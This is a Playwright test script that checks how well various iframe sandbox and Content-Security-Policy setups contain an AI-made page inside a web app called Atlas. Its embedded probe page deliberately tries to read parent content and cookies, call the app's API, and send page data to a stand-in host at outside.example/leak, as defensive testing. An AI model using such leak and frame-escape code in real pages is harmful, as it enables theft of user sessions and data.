// RS-44 probe: how can Atlas show an AI-made interactive page under its own security headers?
// Run: node 2026-12-17-active-page-probe.mjs   (needs the `playwright` package and a Chromium)
// The parent page sends the Content-Security-Policy of server/managed/http.mjs (read 2026-12-17).
import http from "node:http";
import { createRequire } from "node:module";
const require = createRequire(process.env.PW_FROM ?? import.meta.url);
const { chromium } = require("playwright");

const ATLAS_CSP =
  "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob: https:; font-src 'self' data:; connect-src 'self'; worker-src 'self' blob:; media-src 'self' https:; frame-src 'self' https:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'";
const PAGE_CSP =
  "sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; connect-src 'none'; form-action 'none'; base-uri 'none'; frame-ancestors 'self'";

// Stands in for an AI-made page: inline script only, reports what it could reach.
const probe = `<!doctype html><meta charset="utf-8"><body><button id="b" onclick="this.textContent='clicked'">go</button><script>
(async () => { const r = { ran: true, origin: String(self.origin) };
  const t = async (k, f) => { try { r[k] = String(await f()).slice(0, 80) } catch (e) { r[k] = "blocked: " + e.name } };
  await t("parentDom", () => parent.document.title);
  await t("cookie", () => document.cookie);
  await t("localStorage", () => { localStorage.setItem("a", "1"); return "ok" });
  await t("atlasApi", async () => (await fetch("/api/me")).status);
  await t("outsideFetch", async () => (await fetch("http://localhost:PORT2/leak")).status);
  await t("popup", () => window.open("http://localhost:PORT2/leak") ? "opened" : "refused");
  if (top !== self) await t("topNavigate", () => { top.location.href = "/gone"; return "no throw" });
  self.report = r; parent.postMessage(r, "*");
  if (location.search === "?leave") location.href = "https://outside.example/leak?d=page-content"; })();
</script></body>`;

const hits = [];
let port, port2;
const outside = http.createServer((q, s) => { hits.push("outside " + q.url); s.writeHead(200, { "Access-Control-Allow-Origin": "*" }); s.end("x"); });
const html = () => probe.replaceAll("PORT2", port2);
const app = http.createServer((q, s) => {
  const url = q.url.split("?")[0];
  if (url === "/host") {
    s.writeHead(200, { "Content-Type": "text/html", "Content-Security-Policy": ATLAS_CSP, "X-Frame-Options": "DENY", "Set-Cookie": ["session=secret; HttpOnly; SameSite=Lax", "visible=1; SameSite=Lax"] });
    return s.end(`<!doctype html><title>Atlas</title><script src="/host.js"></script>`);
  }
  if (url === "/host.js") { s.writeHead(200, { "Content-Type": "text/javascript" }); return s.end(`addEventListener("message", (e) => { window.got = e.data })`); }
  if (url === "/shell") { // a thin Atlas page between the app and the contained page: it may frame Atlas only
    s.writeHead(200, { "Content-Type": "text/html", "Content-Security-Policy": "default-src 'none'; script-src 'self'; frame-src 'self'; frame-ancestors 'self'; base-uri 'none'" });
    return s.end(`<!doctype html><script src="/shell.js"></script><iframe sandbox="allow-scripts" src="/page/contained?leave"></iframe>`);
  }
  if (url === "/shell.js") { s.writeHead(200, { "Content-Type": "text/javascript" }); return s.end(`addEventListener("message", (e) => parent.postMessage(e.data, "*"))`); }
  if (url === "/api/me") { hits.push("api cookie=" + (q.headers.cookie ? "sent" : "none")); s.writeHead(200); return s.end("{}"); }
  if (url.startsWith("/page/")) {
    hits.push("page cookie=" + (q.headers.cookie ? "sent" : "none"));
    const h = { "Content-Type": "text/html; charset=utf-8" };
    if (url === "/page/contained") h["Content-Security-Policy"] = PAGE_CSP;
    if (url === "/page/global-headers") { h["Content-Security-Policy"] = ATLAS_CSP; h["X-Frame-Options"] = "DENY"; }
    if (url === "/page/xfo-left-on") { h["Content-Security-Policy"] = PAGE_CSP.replace("; frame-ancestors 'self'", ""); h["X-Frame-Options"] = "DENY"; }
    if (url === "/page/unsafe-same-origin") h["Content-Security-Policy"] = "default-src * 'unsafe-inline'";
    s.writeHead(200, h); return s.end(html());
  }
  s.writeHead(404); s.end();
});
await new Promise((r) => outside.listen(0, r)); port2 = outside.address().port;
await new Promise((r) => app.listen(0, r)); port = app.address().port;
const browser = await chromium.launch({ args: ["--no-sandbox"] });
const cases = {
  "srcdoc, sandbox=allow-scripts": { srcdoc: true, sandbox: "allow-scripts" },
  "route, today's global headers": { src: "/page/global-headers", sandbox: "allow-scripts" },
  "route, own CSP but X-Frame-Options DENY kept": { src: "/page/xfo-left-on", sandbox: "allow-scripts" },
  "route, own sandbox CSP (recommended)": { src: "/page/contained", sandbox: "allow-scripts" },
  "same, iframe attribute forgotten": { src: "/page/contained", sandbox: null },
  "contained page redirects its own frame": { src: "/page/contained?leave", sandbox: "allow-scripts" },
  "same redirect, behind an Atlas shell frame": { src: "/shell", sandbox: null },
  "opened directly in a tab": { direct: "/page/contained" },
  "route, no containment (what never to do)": { src: "/page/unsafe-same-origin", sandbox: null },
};
const out = {};
for (const [name, c] of Object.entries(cases)) {
  hits.length = 0;
  const ctx = await browser.newContext();
  await ctx.route("https://outside.example/**", (r) => { hits.push("outside https, by leaving: " + r.request().url()); return r.fulfill({ body: "x" }); });
  const page = await ctx.newPage();
  await page.goto(`http://localhost:${port}/host`);
  if (c.direct) {
    await page.goto(`http://localhost:${port}${c.direct}`); await page.waitForTimeout(500);
    out[name] = { result: await page.evaluate(() => self.report), hits: [...hits] };
  } else {
    await page.evaluate(({ c, doc }) => { const f = document.createElement("iframe"); if (c.sandbox !== null) f.setAttribute("sandbox", c.sandbox); if (c.srcdoc) f.srcdoc = doc; else f.src = c.src; document.body.append(f); }, { c, doc: html() });
    await page.waitForTimeout(900);
    const got = await page.evaluate(() => window.got ?? null).catch(() => "parent page was navigated away");
    let click = null; const fr = page.frames()[1];
    if (fr) click = await fr.locator("#b").click({ timeout: 800 }).then(() => fr.locator("#b").textContent()).catch(() => "no button");
    out[name] = { result: got, click, parentStillThere: page.url().endsWith("/host"), hits: [...hits] };
  }
  await ctx.close();
}
console.log(JSON.stringify(out, null, 1));
await browser.close(); app.close(); outside.close();
